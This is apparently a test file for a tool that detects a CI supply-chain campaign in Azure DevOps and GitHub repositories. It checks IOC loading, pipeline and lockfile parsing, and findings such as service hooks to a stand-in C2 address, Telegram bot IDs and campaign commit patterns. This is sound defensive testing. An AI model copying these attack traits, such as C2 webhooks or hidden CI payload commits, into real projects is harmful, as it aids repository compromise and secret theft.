    assert "IOC set" in capsys.readouterr().out
    assert cli_main(["iocs", "--show"]) == 0
    shown = capsys.readouterr().out
    assert refang("api.telegram[.]org") not in shown


def test_org_listing_without_clone_and_org_checks(tmp_path):
    az = fx.FakeAzureDevOps()
    fx.ado_org(az, [
        {"id": "r1", "name": "one", "project": {"id": "p-web", "name": "web"}, "webUrl": "https://dev.azure.com/acme/web/_git/one"},
        {"id": "r2", "name": "fork", "project": {"id": "p-web", "name": "web"}, "isFork": True},
    ], hooks=[{"createdDate": "2026-11-15T03:00:00Z", "eventType": "git.push", "publisherId": "tfs", "consumerId": "webHooks",
               "consumerInputs": {"url": f"http://{fx.C2_V2}:8080/h"}, "publisherInputs": {"projectId": "p-web"},
               "createdBy": {"displayName": "release-bot"}}],
       audit=[{"actionId": "Pipelines.RunDeleted", "timestamp": "2026-11-15T03:30:00Z", "actorUPN": "release-bot@acme.test", "projectName": "web",
               "ipAddress": "20.9.9.9", "authenticationMechanism": "UserAuthToken"},
              {"actionId": "Extension.Installed", "timestamp": "2026-11-15T04:00:00Z", "actorUPN": "admin@acme.test", "details": "Installed helper"},
              {"actionId": "Git.RepositoryCreated", "timestamp": "2026-11-15T03:20:00Z", "actorUPN": "release-bot@acme.test", "projectName": "web",
               "ipAddress": fx.C2_V2, "authenticationMechanism": "PAT"}])
    az.add("/acme/web/_apis/git/repositories/one", {"id": "r1", "name": "one", "project": {"id": "p-web", "name": "web"}, "defaultBranch": "refs/heads/main"})
    rep = Scan(_cfg(tmp_path, orgs=["https://dev.azure.com/acme"], token=TOKEN, no_clone=True, include_forks=False,
                    ado_transport=az.transport())).run()
    assert [r["repo"] for r in rep["repos"]] == ["acme/web/one"]
    st = _status(rep, "acme/web/one")
    assert st["M3.1"]["status"] == "na" and "not scanned" in st["M3.1"]["note"]
    assert st["M2.5"]["status"] == "fail"  # run deletion from the audit log, attributed to the project
    assert st["M9.7"]["status"] == "fail"  # service hook to a C2 address in this project
    env = {(f["check"], f["severity"]) for f in rep["environment"]["findings"]}
    assert {("M9.7", "high"), ("M9.7", "medium"), ("M9.8", "critical")} <= env  # C2 service hook, new extension, PAT from a C2 IP
    assert {q.method for q in az.requests} == {"GET"}
    audit = [q for q in az.requests if q.url.host == "auditservice.dev.azure.com"]
    assert audit and audit[0].url.params["startTime"].startswith("2026-10-11")  # 30-day baseline before the window


def test_unauthenticated_org_listing_reports_the_reason(tmp_path):
    az = fx.FakeAzureDevOps()
    az.add("/acme/_apis/git/repositories", {"message": "auth"}, status=401)
    rep = Scan(_cfg(tmp_path, orgs=["acme"], ado_transport=az.transport(), no_clone=True)).run()
    assert rep["repos"] == [] and any("sign in with Microsoft Entra ID" in e for e in rep["errors"])


# ---------------------------------------------------------------------------- parsers / names / IOC file


def test_azure_names():
    for url in ("https://dev.azure.com/acme/web/_git/app", "https://acme@dev.azure.com/acme/web/_git/app.git",
                "git@ssh.dev.azure.com:v3/acme/web/app", "https://acme.visualstudio.com/web/_git/app",
                "https://acme.visualstudio.com/DefaultCollection/web/_git/app", "acme/web/app"):
        n = parse_ado(url)
        assert n is not None and n.full == "acme/web/app", url
    spaced = parse_ado("https://dev.azure.com/acme/My%20Project/_git/My%20Repo")
    assert spaced.project == "My Project" and spaced.web_url == "https://dev.azure.com/acme/My%20Project/_git/My%20Repo"
    assert parse_ado("https://dev.azure.com/acme/_git/web").full == "acme/web/web"
    assert parse_ado("https://github.com/acme/app") is None and parse_ado("acme/app") is None
    assert parse_project("https://dev.azure.com/acme/web") == ("acme", "web") and parse_project("acme/web") == ("acme", "web")
    assert parse_org("https://dev.azure.com/acme/") == "acme" and parse_org("bad org") is None
    assert github_name("git@github.com:Owner/Repo.git") == "Owner/Repo"
    assert normalize_key("https://github.com/Owner/Repo") == "owner/repo"
    assert normalize_key("https://dev.azure.com/Acme/Web/_git/App") == "acme/web/app"
    assert parse_subject("sc://acme/My Project/aws prod").key == "acme/my project"


def test_pipeline_analysis():
    info = analyze_pipeline(fx.DEPLOY_YML)
    assert info.persist_credentials and info.npm_install_with_scripts and info.spn_to_script
    assert info.oidc_tasks == ["AzureCLI@2 (prod-arm)"]
    assert {"prod-arm", "github-conn"} <= info.connections
    assert info.repo_resources[0]["name"] == "webdriverio/selenium-standalone"
    assert info.unpinned_templates == ["steps/e2e.yml@selenium (main)"]
    assert [h.check for h in info.hits] == ["M9.1"]
    pinned = fx.DEPLOY_YML.replace("ref: main", "ref: refs/tags/v1.2.0")
    assert analyze_pipeline(pinned).unpinned_templates == []
    assert analyze_pipeline(fx.PIPELINE_YML).groups == {"release-secrets"}
    assert classify("azure-pipelines.yml") == classify(".azure-pipelines/deploy.yml") == classify("build-audit-x1y2z3.yml") == "ci"
    npm_task = "steps:\n  - task: Npm@1\n    inputs:\n      command: ci\n"
    assert analyze_pipeline(npm_task).npm_install_with_scripts
    safe = "steps:\n  - task: Npm@1\n    inputs:\n      command: custom\n      customCommand: ci --ignore-scripts\n"
    assert not analyze_pipeline(safe).npm_install_with_scripts


def test_lockfile_parsers():
    yarn = '"@wdio/cli@^9.0.0", "@wdio/cli@9.1.0":\n  version "9.1.0"\n\nleft-pad@1.3.0:\n  version "1.3.0"\n'
    assert {(p.name, p.version) for p in parse("yarn.lock", yarn)} == {("@wdio/cli", "9.1.0"), ("left-pad", "1.3.0")}
    pnpm = "lockfileVersion: '9.0'\npackages:\n  webdriverio@9.0.0:\n    resolution: {integrity: x}\n    requiresBuild: true\n"
    (p,) = parse("pnpm-lock.yaml", pnpm)
    assert (p.name, p.version, p.install_script) == ("webdriverio", "9.0.0", True)
    assert [(p.name, p.version) for p in parse("composer.lock", fx.COMPOSER_LOCK)] == [("digitalelvis/neuronai-studio", "3.14.3")]
    assert ("github.com/onuragtas/docker-env", "v1.0.278") in {(p.name, p.version) for p in parse("go.sum", fx.GO_SUM)}
    gomod = "module x\nrequire (\n  github.com/onuragtas/docker-env v1.0.280 // indirect\n)\n"
    assert [(p.name, p.version) for p in parse("go.mod", gomod)] == [("github.com/onuragtas/docker-env", "v1.0.280")]


def test_affected_csv_formats(tmp_path):
    a = tmp_path / "a.csv"
    a.write_text("org,project,name,version\nAcme,Web,Infected,v1;v5\n", encoding="utf-8")
    assert load_affected_csv(a)["acme/web/infected"]["versions"] == ["v1", "v5"]
    b = tmp_path / "b.csv"
    b.write_text("# list\nhttps://dev.azure.com/acme/web/_git/one\nhttps://github.com/acme/two.git\nacme/web/three\n", encoding="utf-8")
    assert set(load_affected_csv(b)) == {"acme/web/one", "acme/two", "acme/web/three"}
    c = tmp_path / "c.csv"
    c.write_text("owner,name\nAcme,Infected\n", encoding="utf-8")
    assert set(load_affected_csv(c)) == {"acme/infected"}  # GitHub upstreams still work


def test_ioc_file_validation():
    raw = {"campaign": {"window_start": "2026-11-10T00:00:00Z"}, "network": {"endpoints": [{"value": "not-an-ip"}]}}
    with pytest.raises(IOCError):
        compile_iocs(raw)
    with pytest.raises(IOCError):
        compile_iocs({"campaign": {"window_start": "soon"}})
    with pytest.raises(IOCError):
        compile_iocs({"git": {"probe_blobs": ["not-a-sha"]}})
    with pytest.raises(IOCError):
        compile_iocs({"telegram": {"campaign_bot_ids": ["bot-1"]}})
    with pytest.raises(IOCError):
        compile_iocs({"git": {"pipeline_name_patterns": ["(unclosed"]}})
    iocs = load_iocs()
    assert "vstoken.dev.azure.com" in iocs.oidc_issuers and iocs.task_class("AzureCLI@2") == "cloud-azure"
    # StepSecurity additions
    assert iocs.campaign_start.date().isoformat() == "2026-10-24" and iocs.window_start.date().isoformat() == "2026-11-10"
    assert iocs.generic_ports == [8080, 8081] and "8708988906" in iocs.tg_campaign_bot_ids
    assert iocs.probe_pr_reason({"title": "Fix typo", "description": "Routine dependency audit notes"}) == "description 'Routine dependency audit notes'"
    assert iocs.probe_pr_reason({"title": "docs: dependency audit notes"}) and not iocs.probe_pr_reason({"title": "docs: notes"})
    assert iocs.pipeline_name_match("Dependency Audit x9k2") and not iocs.pipeline_name_match("Dependency Audit report")
    assert {"drunomics/nuxtjs-drupal-ce", "vkuznet/gocurl", "ebukalovestech/2gether"} <= set(iocs.affected_repos)
    gocurl = next(p for p in iocs.packages if p["name"] == "github.com/vkuznet/gocurl")
    assert gocurl["versions"] == ["v0.0.0-20261111095532-8d5aad0cb0da"]


# ---------------------------------------------------------------------------- DDF-Paw threat pack (WFX-015)


def test_ddf_paw_pack_uses_campaign_iocs(tmp_path):
    from ddf_paw.config import Settings
    from ddf_paw.engine import run_scan

    info = fx.build_infected(tmp_path / "infected")
    fx.build_clean(tmp_path / "clean")
    settings = Settings(data_dir=tmp_path / "data", allow_local=True)
    rep = run_scan(str(tmp_path / "infected"), settings)
    row = next(c for c in rep["checklist"] if c["id"] == "WFX-015")
    assert row["status"] == "fail"
    found = [f for f in rep["findings"] if f["check_id"] == "WFX-015"]
    rules = {f["evidence"].get("rule") for f in found}
    assert {"wfx.campaign-build-id", "wfx.campaign-c2", "wfx.campaign-tg-chat", "wfx.campaign-string",
            "wfx.campaign-step", "wfx.campaign-ci-script"} <= rules
    assert any(f["title"].startswith("wfx payload file: .ci-a4oytg.sh") for f in found)
    assert any(f["title"] == "wfx probe file: docs/wfx-audit.md" and f["severity"] == "high" for f in found)
    # WFX-016: the git footprint (branch names, commit subjects, the revert sandwich) - no API here, so no PRs.
    git = {f["title"]: f for f in rep["findings"] if f["check_id"] == "WFX-016"}
    assert {"Campaign branch 'wfx-docs' (probe pull request branch)", "Campaign branch 'chore/ab12cd34' (throwaway payload branch)",
            "Campaign branch 'chore/9f8e7d6c' (throwaway payload branch)"} <= set(git)
    sandwich = git["Sandwich commit: 'chore: add ci helper' undone by 'ci: restore' 40 s later"]
    assert sandwich["severity"] == "critical" and sandwich["evidence"]["revert_commit"] == info["revert"]
    pre = git["Campaign commit message 'chore: add ci helper' (install-hook variant)"]
    assert pre["severity"] == "high" and pre["location"] == f"commit {info['precursor']}"
    row16 = next(c for c in rep["checklist"] if c["id"] == "WFX-016")
    assert row16["status"] == "fail" and "not checked (no Azure DevOps or GitHub API access)" in row16["summary"]
    blob = json.dumps(rep)
    assert fx.BOT_TOKEN not in blob and fx.BOT_TOKEN.split(":")[1] not in blob  # snippets are masked
    clean_rep = run_scan(str(tmp_path / "clean"), settings)
    assert next(c for c in clean_rep["checklist"] if c["id"] == "WFX-015")["status"] == "pass"
